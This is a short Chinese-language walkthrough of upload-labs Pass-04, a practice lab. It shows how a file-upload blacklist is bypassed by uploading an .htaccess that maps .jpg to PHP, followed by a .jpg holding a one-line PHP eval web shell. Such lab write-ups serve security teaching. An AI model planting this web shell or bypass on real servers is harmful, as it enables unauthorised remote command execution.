# upload-labs Pass-04 .htaccess

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-04 |
| 校验 | 黑名单（几乎全禁） |
| 目标 | 用 `.htaccess` 改变解析规则 |

## 一、源码要点

```php
$deny_ext = array(".php",".php5",".php4",".php3",".php2",".html",".htm",
".phtml",".pht",".pHp",".pHp5",".pHp4",".pHp3",".pHp2",".Html",".Htm",
".pHtml",".jsp",".jspa",".jspx",".jsw",".jsv",".jspf",".jspx",".asp",...);
```

**几乎所有可执行后缀都被禁了。**

**但 `.htaccess` 不在黑名单里。**

## 二、绕过（两步）

### 第一步：上传 `.htaccess`

```
filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .jpg
```

**含义：让服务器把 `.jpg` 当 PHP 执行。**

### 第二步：上传图片马 `shell.jpg`

```
filename="shell.jpg"
Content-Type: image/jpeg

<?php @eval($_POST['cmd']); ?>
```

**然后访问 `http://靶场/upload/shell.jpg` → PHP 执行。**

## 三、前提

- Apache 允许 `.htaccess`（`AllowOverride All`）
- 上传目录在该 `.htaccess` 的作用范围内

## 四、一句话

> **黑名单防的是“后缀”，`.htaccess` 改的是“规则”。**
